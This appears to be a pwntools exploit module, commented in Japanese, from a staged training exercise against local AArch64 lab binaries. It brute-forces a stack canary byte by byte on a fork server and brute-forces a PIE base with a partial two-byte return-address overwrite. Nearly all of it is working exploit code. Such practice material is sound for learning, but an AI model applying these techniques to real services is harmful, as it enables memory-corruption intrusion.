"""総当たり系の段階（13 fork-canary / 18 PIE 下位2バイト）"""
from .common import *  # noqa: F401,F403 —— 定数・起動・checksec・リークはここから

def run_level13() -> bool:
    """fork サーバの canary 総当たり。

    子プロセスは fork で作られるので、canary は毎回同じ値。よって
    「間違えると落ちる／当たれば落ちない」だけで 1 バイトずつ確定できる。
    LSB は 0x00 と分かっているので 7 バイト、平均 128 回/バイト。

    サーバは「長さ 2 バイト + 本体」のバイナリ入力なので NUL も送れる。
    """
    io = process("./hello_aarch64_fork")

    def send(payload: bytes) -> bytes:
        io.send(len(payload).to_bytes(2, "little") + payload)
        while True:                       # 子の "child ok" は判定に使えない
            line = io.recvline(timeout=3)
            if not line:
                return b""
            if line.startswith((b"child signal", b"child exit")):
                return line.strip()

    known = b"\x00"
    tries = []
    for _ in range(7):
        hit = None
        for guess in range(256):
            if send(b"A" * 64 + known + bytes([guess])) == b"child exit 0":
                hit = guess
                tries.append(guess + 1)
                break
        if hit is None:
            log.failure("canary を確定できなかった")
            io.close()
            return False
        known += bytes([hit])

    log.success(f"canary={known.hex()} 試行={tries} 合計={sum(tries)}")
    ok = send(b"A" * 64 + known) == b"child exit 0"
    bad = send(b"A" * 64 + b"\x00" + b"\xff" * 7) == b"child signal 6"
    log.info(f"回収した値で通す={ok} / 誤った値で落ちる={bad}")
    io.close()
    return ok and bad


def run_level18() -> bool:
    """PIE の下位 16 ビットだけ書き換えて総当たりする。

    PIE のベースはページ境界なので、戻り先の下位 12 ビットはバイナリ内のオフセット
    そのもの。下位 2 バイトを書けば、ページ内の狙った位置には確実に着地する。
    残る不明は 64KB ブロック内のページ番号 4 ビットだけで、候補は 16 通り。
    fork サーバなら子ごとにベースが変わらないので、16 回試せば必ず当たる。
    """
    elf = ELF("./hello_aarch64_piebrute", checksec=False)
    win_off = elf.symbols["win"]

    io = process("./hello_aarch64_piebrute")
    for k in range(16):
        v = (win_off + (k << 12)) & 0xFFFF          # ページ番号の 4 ビットを振る
        data = b"A" * 256 + b"B" * 8 + p16(v)       # 保存 x29 を埋め、x30 の下位 2 バイトだけ書く
        io.send(bytes([len(data) & 0xFF, len(data) >> 8]) + data)
        out = b""
        while b"child exit" not in out and b"child signal" not in out:
            chunk = io.recv(timeout=2)
            if not chunk:
                break
            out += chunk
        if b"PWNED_PIE_AARCH64" in out:
            log.success(f"k={k} v={v:#06x} win={win_off:#x}（{k + 1} 回目で当たり）")
            io.close()
            return True
    io.close()
    return False
